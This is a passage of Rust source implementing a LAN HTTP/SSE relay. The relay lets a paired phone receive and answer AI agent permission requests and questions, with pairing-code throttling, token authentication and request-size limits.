// Portions ported from Open Island (https://github.com/Octane0411/open-vibe-island), Copyright (C) Octane0411 and contributors, GPL-3.0.
//! Phone / watch notification relay (port of Open Island's `WatchHTTPEndpoint` and `WatchNotificationRelay`).
//!
//! A small HTTP endpoint, off by default, that a phone on the same network opens to get a push (Server-Sent Events) when an agent
//! needs a permission or answers a question or finishes a task, and to answer from the phone:
//!
//! - `GET /` the phone page (no token: it only holds the pair screen)
//! - `POST /pair` `{"code":"1234"}` -> `{"token":"...","serverId":"..."}` (4-digit code, valid two minutes, regenerated after each pairing)
//! - `GET /events` SSE stream (`Authorization: Bearer <token>`)
//! - `POST /resolution` `{"requestID":"...","action":"Allow"}` (the option label for a question)
//! - `GET /status` `{"connected":bool,"activeSessionCount":n}`
//! - `GET /whoami` with `x-relay-nonce: <nonce>` -> `{"serverId":"..."}` and `x-relay-proof: <sha256 hex>[,...]`: no token is sent or needed; a phone
//!   checks that the relay knows its token ([`relay_proof`]) before it sends that token anywhere (`GET /events` answers the same header too)
//!
//! The listener is reachable from the LAN while it runs, which Open Island's was too, so this port adds what an exposed listener
//! needs: a throttle on wrong pairing codes, header (16 KB) and body (4 KB) ceilings, read timeouts, a cap on connections and on
//! event streams, and a bounded queue per stream (a phone that stops reading is dropped, like a stuck WebSocket client in `ws.rs`).
//!
//! The pure parts (`PairingState`, the SSE encoder, `Relay`) take the time as an argument and do no I/O, so they are unit tested
//! without a socket. `WatchService` joins them with the bridge's permission queue through [`Hooks`]; the process-wide instance and
//! its start / stop live at the end of this file and are driven by `handle_control` (`/watch` on the main router).
//!
//! While the listener runs the computer also announces `_vibeplay-watch._tcp` over Bonjour (`bonjour.rs`) on the port it bound, which is
//! how the iPhone app in `apps/ios` finds it. That announcement fails open: without it the relay is unchanged and a phone is given
//! `host:port`. The iPhone app's wire contract (paths, status codes, field names, event names) is the one listed above.

use crate::bonjour::{self, Advertiser};
use crate::limits::WS_CLIENT_QUEUE;
use crate::permissions::{PermissionEvent, Permissions, Request as PermissionRequest};
use crate::security::tokens_equal;
use bytes::Bytes;
use http_body_util::combinators::BoxBody;
use http_body_util::{BodyExt, Full, Limited};
use hyper::body::{Body, Frame, Incoming};
use hyper::header::{self, HeaderValue};
use hyper::{Method, Request, Response};
use hyper_util::rt::{TokioIo, TokioTimer};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::convert::Infallible;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::{Path, PathBuf};
use std::pin::Pin;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, MutexGuard, OnceLock, Weak};
use std::task::{Context, Poll};
use std::time::{Duration, Instant};
use tokio::io::{AsyncRead, AsyncWrite};
use tokio::net::TcpListener;
use tokio::sync::mpsc::{channel, Receiver, Sender};
use tokio::sync::Semaphore;
use tokio::task::JoinHandle;
use waitplay_core::client::Choice;
use waitplay_core::protocol::agent_display_name;
use waitplay_core::AgentSessionInfo;

/// First port tried when `WAITPLAY_WATCH_PORT` is not set.
pub const DEFAULT_PORT: u16 = 3151;
/// Ports tried in a row when the first is taken.
pub const PORT_TRIES: u16 = 8;
pub const PAIRING_CODE_LENGTH: usize = 4;
/// A code is valid this long (strictly: it is expired once older than this).
pub const PAIRING_CODE_EXPIRY: Duration = Duration::from_secs(120);
/// Wrong codes tolerated within [`WRONG_ATTEMPT_WINDOW`]; the next one regenerates the code and locks pairing.
pub const MAX_WRONG_ATTEMPTS: u32 = 5;
pub const WRONG_ATTEMPT_WINDOW: Duration = Duration::from_secs(60);
/// The first lockout; each one in a row doubles it (30 s, 1 min, 2 min ... up to about an hour).
pub const PAIRING_LOCKOUT: Duration = Duration::from_secs(30);
/// An hour without a lockout and the escalation starts over.
const LOCKOUT_FORGOTTEN: Duration = Duration::from_secs(3600);
/// Paired phones kept; pairing a further one forgets the oldest.
pub const MAX_PAIRED_TOKENS: usize = 16;
pub const MAX_HEADER_BYTES: usize = 16 * 1024;
pub const MAX_BODY_BYTES: usize = 4 * 1024;
pub const MAX_CONNECTIONS: usize = 64;
pub const MAX_SSE_CLIENTS: usize = 8;
/// Pending requests the relay remembers (the bridge itself holds at most 16).
const MAX_TRACKED: usize = 64;
pub const SSE_KEEPALIVE: Duration = Duration::from_secs(15);
pub const HEADER_READ_TIMEOUT: Duration = Duration::from_secs(10);
pub const BODY_READ_TIMEOUT: Duration = Duration::from_secs(10);
/// A connection that is not an event stream is closed after this long, however slowly its peer reads or writes.
pub const CONNECTION_DEADLINE: Duration = Duration::from_secs(30);
/// The summary of a permission request, as long as it may get on a phone.
pub const MAX_SUMMARY_CHARS: usize = 200;
/// The header a phone sends a fresh nonce in, and the one the relay answers with [`relay_proof`]s.
const NONCE_HEADER: &str = "x-relay-nonce";
const PROOF_HEADER: &str = "x-relay-proof";

const PAGE: &str = include_str!("../assets/watch.html");

// ---------------------------------------------------------------------------------------------------------------------------------
// SSE event types (WatchSSEEvent and the payload structs)
// ---------------------------------------------------------------------------------------------------------------------------------

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct WatchPermissionEvent {
    #[serde(rename = "sessionID")]
    pub session_id: String,
    #[serde(rename = "agentTool")]
    pub agent_tool: String,
    pub title: String,
    pub summary: String,
    #[serde(rename = "workingDirectory", skip_serializing_if = "Option::is_none")]
    pub working_directory: Option<String>,
    #[serde(rename = "primaryAction")]
    pub primary_action: String,
    #[serde(rename = "secondaryAction")]
    pub secondary_action: String,
    #[serde(rename = "requestID")]
    pub request_id: String,
    /// The summary shows only the start of the request (it ends with a notice saying so): the phone must not offer Allow and the relay
    /// refuses an Allow for it, so a long command cannot hide its dangerous tail behind a button.
    pub truncated: bool,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct WatchQuestionEvent {
    #[serde(rename = "sessionID")]
    pub session_id: String,
    #[serde(rename = "agentTool")]
    pub agent_tool: String,
    pub title: String,
    pub options: Vec<String>,
    #[serde(rename = "requestID")]
    pub request_id: String,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct WatchCompletionEvent {
    #[serde(rename = "sessionID")]
    pub session_id: String,
    #[serde(rename = "agentTool")]
    pub agent_tool: String,
    pub summary: String,
}

/// Sent when an actionable request has been resolved on the computer (or by another phone).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct WatchResolvedEvent {
    #[serde(rename = "requestID")]
    pub request_id: String,
    #[serde(rename = "sessionID")]
    pub session_id: String,
}

#[derive(Clone, Debug, PartialEq)]
pub enum WatchSseEvent {
    PermissionRequested(WatchPermissionEvent),
    QuestionAsked(WatchQuestionEvent),
    SessionCompleted(WatchCompletionEvent),
    ActionableStateResolved(WatchResolvedEvent),
}

impl WatchSseEvent {
    pub fn name(&self) -> &'static str {
        match self {
            WatchSseEvent::PermissionRequested(_) => "permissionRequested",
            WatchSseEvent::QuestionAsked(_) => "questionAsked",
            WatchSseEvent::SessionCompleted(_) => "sessionCompleted",
            WatchSseEvent::ActionableStateResolved(_) => "actionableStateResolved",
        }
    }

    /// `event: <name>\ndata: <json>\n\n` (`sseString()`); the JSON is one line, so a field can never end the frame early.
    pub fn sse_string(&self) -> String {
        let data = match self {
            WatchSseEvent::PermissionRequested(e) => serde_json::to_string(e),
            WatchSseEvent::QuestionAsked(e) => serde_json::to_string(e),
            WatchSseEvent::SessionCompleted(e) => serde_json::to_string(e),
            WatchSseEvent::ActionableStateResolved(e) => serde_json::to_string(e),
        }
        .unwrap_or_else(|_| "{}".to_string());
        format!("event: {}\ndata: {}\n\n", self.name(), data)
    }
}

#[derive(Deserialize)]
struct PairRequest {
    code: String,
}

#[derive(Deserialize)]
struct ResolutionRequest {
    #[serde(rename = "requestID")]
    request_id: String,
    action: String,
}

// ---------------------------------------------------------------------------------------------------------------------------------
// Pairing
// ---------------------------------------------------------------------------------------------------------------------------------

/// What `POST /pair` answers.
#[derive(Clone, Debug, PartialEq)]
pub enum PairOutcome {
    /// 200 with the new token.
    Paired(String),
    /// 403.
    WrongCode,
    /// 410; the code was regenerated.
    Expired,
    /// 429: too many wrong codes; pairing is refused for this many more seconds.
    Locked { retry_after_secs: u64 },
}

impl PairOutcome {
    pub fn status(&self) -> u16 {
        match self {
            PairOutcome::Paired(_) => 200,
            PairOutcome::WrongCode => 403,
            PairOutcome::Expired => 410,
            PairOutcome::Locked { .. } => 429,
        }
    }
}

fn random_bytes<const N: usize>() -> [u8; N] {
    let mut bytes = [0u8; N];
    getrandom::fill(&mut bytes).expect("operating system random number generator unavailable");
    bytes
}

/// `PAIRING_CODE_LENGTH` random digits, each uniform (bytes above 249 are skipped so `% 10` has no bias).
fn random_code() -> String {
    let mut code = String::with_capacity(PAIRING_CODE_LENGTH);
    while code.len() < PAIRING_CODE_LENGTH {
        for b in random_bytes::<8>() {
            if b < 250 && code.len() < PAIRING_CODE_LENGTH {
                code.push((b'0' + b % 10) as char);
            }
        }
    }
    code
}

/// A random 32-hex-digit token (128 bits).
fn random_token() -> String {
    random_bytes::<16>().iter().map(|b| format!("{:02x}", b)).collect()
}

/// The proof a relay gives (`x-relay-proof`) that it knows `token`: `sha256("vibeplay-relay-proof\0" + token + "\0" + nonce)` in lower-case
/// hex. A phone sends a fresh nonce and only then lets the token leave the phone, so a program on the network that merely answers
/// where the computer used to be learns nothing and cannot pose as the relay. (Plain HTTP: this stops impersonation, not eavesdropping.)
pub fn relay_proof(token: &str, nonce: &str) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(b"vibeplay-relay-proof\0");
    h.update(token.as_bytes());
    h.update(b"\0");
    h.update(nonce.as_bytes());
    h.finalize().iter().map(|b| format!("{:02x}", b)).collect()
}

/// A nonce a phone may send: 16 to 128 letters, digits, `-` or `_` (the app sends 32 hex digits).
fn is_nonce(nonce: &str) -> bool {
    (16..=128).contains(&nonce.len()) && nonce.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

const SERVER_ID_FILE: &str = "phone-relay-id";

/// Where the relay's id is kept: next to the other per-user data of the app.
fn server_id_file() -> PathBuf {
    waitplay_core::paths::app_support_dir().join(SERVER_ID_FILE)
}

/// A server id is 32 lower-case hex digits.
fn is_server_id(s: &str) -> bool {
    s.len() == 32 && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

/// The id stored in `path`, or a new one (written there) when the file is missing or does not hold one.
fn load_or_create_server_id(path: &Path) -> String {
    if let Ok(text) = std::fs::read_to_string(path) {
        let id = text.trim();
        if is_server_id(id) {
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600));
            }
            return id.to_string();
        }
    }
    create_server_id(path)
}

/// A new random id, stored in `path` (replacing the old one). When it cannot be stored the relay still runs with it until it stops; phones
/// then have to pair again after a restart, which is said on the console.
fn create_server_id(path: &Path) -> String {
    let id = random_token();
    if let Err(e) = write_private(path, id.as_bytes()) {
        eprintln!("[Vibe Play Bridge] could not store the phone relay id in {}: {} (phones have to pair again after a restart)", path.display(), e);
    }
    id
}

/// Writes `contents` to a new `0600` file next to `path` (never following a file or link planted at the temporary name) and renames it
/// over `path`, so a stale file with looser permissions does not keep its mode. On Windows the per-user data folder is private by default.
fn write_private(path: &Path, contents: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    let dir = path.parent().filter(|d| !d.as_os_str().is_empty()).unwrap_or(Path::new("."));
    std::fs::create_dir_all(dir)?;
    let tmp = dir.join(format!(".{}.{}.tmp", SERVER_ID_FILE, std::process::id()));
    let _ = std::fs::remove_file(&tmp);
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let result = (|| {
        let mut f = opts.open(&tmp)?;
        f.write_all(contents)?;
        f.sync_all()?;
        std::fs::rename(&tmp, path)
    })();
    if result.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    result
}

/// The pairing code, the paired tokens and the guess throttle. Time is always passed in.
pub struct PairingState {
    code: String,
    generated_at: Instant,
    tokens: Vec<String>,
    wrong_attempts: u32,
    window_started: Instant,
    locked_until: Option<Instant>,
    /// Lockouts in a row (reset by a pairing, or by an hour without one): each doubles the next lock, so a guesser that waits it out
    /// gets a handful of tries per hour, not per minute.
    lockouts: u32,
    last_lockout: Option<Instant>,
}

impl PairingState {
    pub fn new(now: Instant) -> PairingState {
        PairingState { code: random_code(), generated_at: now, tokens: Vec::new(), wrong_attempts: 0, window_started: now, locked_until: None, lockouts: 0, last_lockout: None }
    }

    /// A state with a known code (tests).
    pub fn with_code(code: &str, now: Instant) -> PairingState {
        PairingState { code: code.to_string(), ..PairingState::new(now) }
    }

    fn new_code(&mut self, now: Instant) {
        // a fresh code is never the one it replaces
        loop {
            let code = random_code();
            if code != self.code {
                self.code = code;
                break;
            }
        }
        self.generated_at = now;
    }

    /// Forces a new code (`regeneratePairingCode`); also ends a lockout, since only the owner of the computer can ask for it.
    pub fn regenerate(&mut self, now: Instant) {
        self.new_code(now);
        self.wrong_attempts = 0;
        self.locked_until = None;
    }

    pub fn is_expired(&self, now: Instant) -> bool {
        now.saturating_duration_since(self.generated_at) > PAIRING_CODE_EXPIRY
    }

    /// The current code, regenerated first when it expired (`currentCode()`).
    pub fn current_code(&mut self, now: Instant) -> &str {
        if self.is_expired(now) {
            self.new_code(now);
        }
        &self.code
    }

    /// Seconds the current code stays valid (0 when expired).
    pub fn expires_in_secs(&self, now: Instant) -> u64 {
        PAIRING_CODE_EXPIRY.saturating_sub(now.saturating_duration_since(self.generated_at)).as_secs()
    }

    /// Forgets every token (`revokeAllTokens`); returns how many there were.
    pub fn revoke_all(&mut self) -> usize {
        let n = self.tokens.len();
        self.tokens.clear();
        n
    }

    pub fn token_count(&self) -> usize {
        self.tokens.len()
    }

    /// Whether `token` was issued by [`PairingState::pair`]. Every stored token is compared, whatever the outcome.
    pub fn authenticate(&self, token: &str) -> bool {
        let mut ok = false;
        for t in &self.tokens {
            ok |= tokens_equal(t, token);
        }
        ok
    }

    /// [`relay_proof`] for every issued token (a phone's token is not named in `/whoami`, which carries none): the phone looks for its own.
    pub fn proofs(&self, nonce: &str) -> Vec<String> {
        self.tokens.iter().map(|t| relay_proof(t, nonce)).collect()
    }

    /// `handlePair` after the body was parsed: lockout, then expiry (410, regenerates), then the comparison. A success issues a token
    /// and regenerates the code; a wrong code counts towards the throttle.
    pub fn pair(&mut self, code: &str, now: Instant) -> PairOutcome {
        if let Some(until) = self.locked_until {
            if now < until {
                return PairOutcome::Locked { retry_after_secs: until.saturating_duration_since(now).as_secs() + 1 };
            }
            self.locked_until = None;
        }
        if self.is_expired(now) {
            self.new_code(now);
            return PairOutcome::Expired;
        }
        if !tokens_equal(code, &self.code) {
            if now.saturating_duration_since(self.window_started) > WRONG_ATTEMPT_WINDOW {
                self.window_started = now;
                self.wrong_attempts = 0;
            }
            self.wrong_attempts += 1;
            if self.wrong_attempts >= MAX_WRONG_ATTEMPTS {
                self.new_code(now);
                self.wrong_attempts = 0;
                if self.last_lockout.is_some_and(|t| now.saturating_duration_since(t) > LOCKOUT_FORGOTTEN) {
                    self.lockouts = 0;
                }
                self.lockouts = (self.lockouts + 1).min(8);
                self.last_lockout = Some(now);
                self.locked_until = Some(now + PAIRING_LOCKOUT * 2u32.pow(self.lockouts - 1));
            }
            return PairOutcome::WrongCode;
        }
        let token = random_token();
        if self.tokens.len() >= MAX_PAIRED_TOKENS {
            self.tokens.remove(0);
        }
        self.tokens.push(token.clone());
        self.new_code(now);
        self.wrong_attempts = 0;
        self.lockouts = 0;
        PairOutcome::Paired(token)
    }
}

// ---------------------------------------------------------------------------------------------------------------------------------
// Relay (WatchNotificationRelay)
// ---------------------------------------------------------------------------------------------------------------------------------

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PendingRequestKind {
    Permission,
    Question,
}

/// What a phone's answer means for the request it names.
#[derive(Clone, Debug, PartialEq)]
pub struct Resolution {
    pub session_id: String,
    pub kind: PendingRequestKind,
    /// A permission: the action was "allow" (any case); anything else is a denial.
    pub approved: bool,
    /// A question: the action is the answer (the option's label).
    pub answer: Option<String>,
}

/// `requestID -> (sessionID, kind)` for the requests a phone may still answer, in the order they were announced, and the SSE events
/// each bridge event turns into. No I/O: the caller pushes what the `notify_*` methods return.
#[derive(Default)]
pub struct Relay {
    pending: Vec<(String, String, PendingRequestKind)>,
}

impl Relay {
    pub fn new() -> Relay {
        Relay::default()
    }

    fn track_pending_request(&mut self, request_id: &str, session_id: &str, kind: PendingRequestKind) {
        self.pending.retain(|(id, _, _)| id != request_id);
        if self.pending.len() >= MAX_TRACKED {
            self.pending.remove(0);
        }
        self.pending.push((request_id.to_string(), session_id.to_string(), kind));
    }

    /// `lookupPendingRequest`: takes the request out of the table.
    fn lookup_pending_request(&mut self, request_id: &str) -> Option<(String, PendingRequestKind)> {
        let i = self.pending.iter().position(|(id, _, _)| id == request_id)?;
        let (_, session, kind) = self.pending.remove(i);
        Some((session, kind))
    }

    /// `removeAllPendingRequests(forSession:)`: every request of the session, in announcement order. A session can have several at
    /// once (subagents ask in parallel); clearing only the first would leave stale cards on the phone.
    pub fn remove_all_pending(&mut self, session_id: &str) -> Vec<String> {
        let mut removed = Vec::new();
        self.pending.retain(|(id, session, _)| {
            if session == session_id {
                removed.push(id.clone());
                false
            } else {
                true
            }
        });
        removed
    }

    /// How many requests are tracked, all or one session's (`pendingRequestCountForTests`).
    pub fn pending_count(&self, session_id: Option<&str>) -> usize {
        match session_id {
            None => self.pending.len(),
            Some(s) => self.pending.iter().filter(|(_, session, _)| session == s).count(),
        }
    }

    pub fn is_tracked(&self, request_id: &str) -> bool {
        self.pending.iter().any(|(id, _, _)| id == request_id)
    }

    /// `.permissionRequested`: remembers the request and returns the push.
    pub fn notify_permission_requested(&mut self, event: WatchPermissionEvent) -> WatchSseEvent {
        self.track_pending_request(&event.request_id, &event.session_id, PendingRequestKind::Permission);
        WatchSseEvent::PermissionRequested(event)
    }

    /// `.questionAsked`.
    pub fn notify_question_asked(&mut self, event: WatchQuestionEvent) -> WatchSseEvent {
        self.track_pending_request(&event.request_id, &event.session_id, PendingRequestKind::Question);
        WatchSseEvent::QuestionAsked(event)
    }

    /// `.sessionCompleted`.
    pub fn notify_session_completed(&self, event: WatchCompletionEvent) -> WatchSseEvent {
        WatchSseEvent::SessionCompleted(event)
    }

    /// `.actionableStateResolved`: clears every pending request of the session and returns one push for each.
    pub fn notify_actionable_state_resolved(&mut self, session_id: &str) -> Vec<WatchSseEvent> {
        self.remove_all_pending(session_id)
            .into_iter()
            .map(|request_id| WatchSseEvent::ActionableStateResolved(WatchResolvedEvent { request_id, session_id: session_id.to_string() }))
            .collect()
    }

    /// One request was resolved (the bridge names the request, not only its session). Always returns the push: a phone that never
    /// saw the request ignores it, one that did drops its card.
    pub fn notify_request_resolved(&mut self, request_id: &str, session_id: &str) -> WatchSseEvent {
        self.lookup_pending_request(request_id);
        WatchSseEvent::ActionableStateResolved(WatchResolvedEvent { request_id: request_id.to_string(), session_id: session_id.to_string() })
    }

    /// `setupResolutionHandler`: what a phone's `action` means for `request_id`; the request leaves the table. `None` for an unknown
    /// request.
    pub fn resolve(&mut self, request_id: &str, action: &str) -> Option<Resolution> {
        self.resolve_with(request_id, action, |_| None)
    }

    /// [`Relay::resolve`] with the original's `sessionLookup` fallback for a request the table does not know.
    pub fn resolve_with(&mut self, request_id: &str, action: &str, lookup: impl FnOnce(&str) -> Option<(String, PendingRequestKind)>) -> Option<Resolution> {
        let (session_id, kind) = self.lookup_pending_request(request_id).or_else(|| lookup(request_id))?;
        Some(match kind {
            PendingRequestKind::Permission => Resolution { session_id, kind, approved: action.to_lowercase() == "allow", answer: None },
            PendingRequestKind::Question => Resolution { session_id, kind, approved: false, answer: Some(action.to_string()) },
        })
    }

    /// Puts a request back after the bridge refused the answer, so the phone can answer again.
    pub fn restore(&mut self, request_id: &str, resolution: &Resolution) {
        self.track_pending_request(request_id, &resolution.session_id, resolution.kind);
    }
}

// ---------------------------------------------------------------------------------------------------------------------------------
// Service: pairing + relay + event streams, joined to the bridge through Hooks
// ---------------------------------------------------------------------------------------------------------------------------------

/// What the service needs from the bridge.
#[derive(Clone)]
pub struct Hooks {
    /// `Permissions::decide_with`.
    pub decide: Arc<dyn Fn(&str, &str, &Choice) -> bool + Send + Sync>,
    /// The requests waiting right now (`Permissions::peek`), so a phone that connects late still sees them.
    pub pending: Arc<dyn Fn() -> Vec<PermissionRequest> + Send + Sync>,
    /// The agent's working directory of a session, when known.
    pub working_directory: Arc<dyn Fn(&str) -> Option<String> + Send + Sync>,
    /// `/status`'s `activeSessionCount`.
    pub active_sessions: Arc<dyn Fn() -> usize + Send + Sync>,
}

impl Hooks {
    /// Hooks over a permission queue alone (no session information).
    pub fn for_permissions(permissions: Arc<Permissions>) -> Hooks {
        let decide = permissions.clone();
        Hooks {
            decide: Arc::new(move |id, behavior, choice| decide.decide_with(id, behavior, choice)),
            pending: Arc::new(move || permissions.peek()),
            working_directory: Arc::new(|_| None),
            active_sessions: Arc::new(|| 0),
        }
    }
}

/// What a phone's resolution turned into.
#[derive(Clone, Debug, PartialEq)]
pub enum ResolutionOutcome {
    Accepted,
    /// No such pending request (already answered, expired or never announced): 404.
    Unknown,
    /// The request exists but the answer does not fit it (a question's answer must be one of its options): 409.
    Rejected,
    /// A permission whose summary was shortened for the phone cannot be allowed from it (409); Deny and answers to questions still can.
    NeedsComputer,
}

struct Client {
    tx: Sender<Bytes>,
}

struct Inner {
    pairing: PairingState,
    relay: Relay,
    clients: HashMap<u64, Client>,
    next_client: u64,
    /// The relay's identity (32 hex digits), read from disk on first use; a new one replaces it when every pairing is revoked.
    server_id: Option<String>,
}

pub struct WatchService {
    inner: Mutex<Inner>,
    hooks: Hooks,
    keepalive: Duration,
    /// Where the server id is kept; `None` keeps it in memory only (tests).
    server_id_file: Option<PathBuf>,
}

/// What a request becomes on the phone.
enum RequestEvent {
    Permission(WatchPermissionEvent),
    Question(WatchQuestionEvent),
}

/// The last component of a path, for the phone: it says which project without telling where on the disk the user keeps it.
fn folder_name(path: &str) -> Option<String> {
    let trimmed = path.trim_end_matches(['/', '\\']);
    let name = trimmed.rsplit(['/', '\\']).next().unwrap_or("");
    if name.is_empty() {
        None
    } else {
        Some(name.chars().take(80).collect())
    }
}

fn clip_chars(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        s.to_string()
    } else {
        let mut out: String = s.chars().take(max.saturating_sub(1)).collect();
        out.push('\u{2026}');
        out
    }
}

/// What the phone is told when it only gets the start of a summary.
const SHORTENED_NOTICE: &str = " \u{2026} (shortened: answer on your computer)";

/// Whether a summary is longer than a phone is shown. Anything the bridge itself cut (it keeps 300 characters, more than
/// [`MAX_SUMMARY_CHARS`]) is long here too, so a request shortened on the way in is never mistaken for a whole one.
fn summary_is_truncated(summary: &str) -> bool {
    summary.chars().count() > MAX_SUMMARY_CHARS
}

/// The summary for the phone and whether it was shortened. A shortened one is exactly [`MAX_SUMMARY_CHARS`] long and ends with
/// [`SHORTENED_NOTICE`], so that however the phone lays it out the shortening is the last thing it reads.
fn phone_summary(summary: &str) -> (String, bool) {
    if !summary_is_truncated(summary) {
        return (summary.to_string(), false);
    }
    let mut out: String = summary.chars().take(MAX_SUMMARY_CHARS - SHORTENED_NOTICE.chars().count()).collect();
    out.push_str(SHORTENED_NOTICE);
    (out, true)
}

/// `Task completed in 3m 12s`; just `Task completed` when the duration is unknown.
pub fn completion_summary(duration_ms: Option<i64>) -> String {
    let Some(ms) = duration_ms.filter(|ms| *ms >= 0) else { return "Task completed".to_string() };
    let secs = ms / 1000;
    let text = if secs < 60 {
        format!("{}s", secs)
    } else if secs < 3600 {
        format!("{}m {}s", secs / 60, secs % 60)
    } else {
        format!("{}h {}m", secs / 3600, (secs % 3600) / 60)
    };
    format!("Task completed in {}", text)
}

impl WatchService {
    /// A relay whose id is kept in the per-user data folder.
    pub fn new(hooks: Hooks) -> Arc<WatchService> {
        WatchService::with_server_id_file(hooks, Some(server_id_file()))
    }

    /// A relay whose id is kept in `server_id_file`, or only in memory for `None`.
    pub fn with_server_id_file(hooks: Hooks, server_id_file: Option<PathBuf>) -> Arc<WatchService> {
        Arc::new(WatchService {
            inner: Mutex::new(Inner { pairing: PairingState::new(Instant::now()), relay: Relay::new(), clients: HashMap::new(), next_client: 0, server_id: None }),
            hooks,
            keepalive: SSE_KEEPALIVE,
            server_id_file,
        })
    }

    /// [`WatchService::new`] with a different keep-alive interval (tests).
    pub fn with_keepalive(hooks: Hooks, keepalive: Duration) -> Arc<WatchService> {
        let svc = WatchService::new(hooks);
        match Arc::try_unwrap(svc) {
            Ok(mut s) => {
                s.keepalive = keepalive;
                Arc::new(s)
            }
            Err(shared) => shared,
        }
    }

    fn lock(&self) -> MutexGuard<'_, Inner> {
        self.inner.lock().unwrap_or_else(|e| e.into_inner())
    }

    // pairing

    /// The relay's identity: stable across restarts (it is kept on disk) until every pairing is revoked. Phones remember it and
    /// connect only to a service that announces it.
    pub fn server_id(&self) -> String {
        let mut g = self.lock();
        if let Some(id) = &g.server_id {
            return id.clone();
        }
        let id = match &self.server_id_file {
            Some(path) => load_or_create_server_id(path),
            None => random_token(),
        };
        g.server_id = Some(id.clone());
        id
    }

    /// [`relay_proof`] of every issued token for `nonce` (`GET /whoami`).
    pub fn proofs(&self, nonce: &str) -> Vec<String> {
        self.lock().pairing.proofs(nonce)
    }

    pub fn pair(&self, code: &str) -> PairOutcome {
        self.lock().pairing.pair(code, Instant::now())
    }

    pub fn is_authorized(&self, token: &str) -> bool {
        self.lock().pairing.authenticate(token)
    }

    /// The code to show and the seconds it is still valid.
    pub fn current_code(&self) -> (String, u64) {
        let now = Instant::now();
        let mut g = self.lock();
        let code = g.pairing.current_code(now).to_string();
        (code, g.pairing.expires_in_secs(now))
    }

    pub fn regenerate_code(&self) {
        self.lock().pairing.regenerate(Instant::now());
    }

    /// Forgets every token, disconnects every event stream and takes a new server id: phones that were paired know the old one and
    /// stop trusting this relay.
    pub fn revoke_all(&self) {
        let mut g = self.lock();
        g.pairing.revoke_all();
        g.clients.clear();
        g.server_id = Some(match &self.server_id_file {
            Some(path) => create_server_id(path),
            None => random_token(),
        });
    }

    pub fn paired_count(&self) -> usize {
        self.lock().pairing.token_count()
    }

    pub fn client_count(&self) -> usize {
        self.lock().clients.len()
    }

    /// Ends every event stream (the listener was stopped); the tokens stay.
    pub fn disconnect_all(&self) {
        self.lock().clients.clear();
    }

    pub fn active_session_count(&self) -> usize {
        (self.hooks.active_sessions)()
    }

    // pushes

    fn push_locked(g: &mut Inner, event: &WatchSseEvent) {
        let frame = Bytes::from(event.sse_string());
        // a client whose queue is full (it stopped reading) or gone is dropped, never buffered for
        g.clients.retain(|_, c| c.tx.try_send(frame.clone()).is_ok());
    }

    /// `pushEvent`: to every connected phone.
    pub fn push_event(&self, event: &WatchSseEvent) {
        let mut g = self.lock();
        Self::push_locked(&mut g, event);
    }

    fn build_request_event(&self, r: &PermissionRequest) -> RequestEvent {
        let agent_tool = agent_display_name(if r.agent.is_empty() { &r.session_id } else { &r.agent });
        if r.kind == "question" {
            let title = if !r.question.is_empty() { r.question.clone() } else { r.questions.first().map(|q| q.question.clone()).unwrap_or_else(|| "Question".to_string()) };
            return RequestEvent::Question(WatchQuestionEvent {
                session_id: r.session_id.clone(),
                agent_tool,
                title: clip_chars(&title, MAX_SUMMARY_CHARS),
                // only a single-choice question can be answered by naming one option; the others show an empty list
                options: r.options.clone(),
                request_id: r.id.clone(),
            });
        }
        let (summary, truncated) = phone_summary(&r.summary);
        RequestEvent::Permission(WatchPermissionEvent {
            session_id: r.session_id.clone(),
            agent_tool,
            title: if r.tool.is_empty() { "Permission request".to_string() } else { r.tool.clone() },
            summary,
            working_directory: (self.hooks.working_directory)(&r.session_id).as_deref().and_then(folder_name),
            primary_action: "Allow".to_string(),
            secondary_action: "Deny".to_string(),
            request_id: r.id.clone(),
            truncated,
        })
    }

    fn announce_locked(g: &mut Inner, event: RequestEvent) -> WatchSseEvent {
        match event {
            RequestEvent::Permission(e) => g.relay.notify_permission_requested(e),
            RequestEvent::Question(e) => g.relay.notify_question_asked(e),
        }
    }

    /// A request was created (the bridge's `PermissionEvent::Created`): pushes `permissionRequested` / `questionAsked`.
    pub fn on_request_created(&self, r: &PermissionRequest) {
        if self.client_count() == 0 {
            return;
        }
        let event = self.build_request_event(r);
        let mut g = self.lock();
        let sse = Self::announce_locked(&mut g, event);
        Self::push_locked(&mut g, &sse);
    }

    /// A request stopped waiting, however: pushes `actionableStateResolved` and forgets it.
    pub fn on_request_resolved(&self, request_id: &str, session_id: &str) {
        let mut g = self.lock();
        let sse = g.relay.notify_request_resolved(request_id, session_id);
        Self::push_locked(&mut g, &sse);
    }

    /// A session completed: pushes `sessionCompleted`.
    pub fn on_session_completed(&self, session: &AgentSessionInfo) {
        if self.client_count() == 0 {
            return;
        }
        let agent_tool = session.agent_display_name.clone().unwrap_or_else(|| agent_display_name(session.agent.as_str()));
        let mut g = self.lock();
        let sse = g.relay.notify_session_completed(WatchCompletionEvent {
            session_id: session.session_id.clone(),
            agent_tool,
            summary: completion_summary(session.last_task_duration_ms),
        });
        Self::push_locked(&mut g, &sse);
    }

    /// Opens an event stream, or `None` at [`MAX_SSE_CLIENTS`]. The stream starts with `: connected` and the requests waiting now.
    pub fn open_stream(self: &Arc<Self>) -> Option<SseBody> {
        if self.client_count() >= MAX_SSE_CLIENTS {
            return None;
        }
        // asked before locking: the bridge may report expired requests to this service while it answers
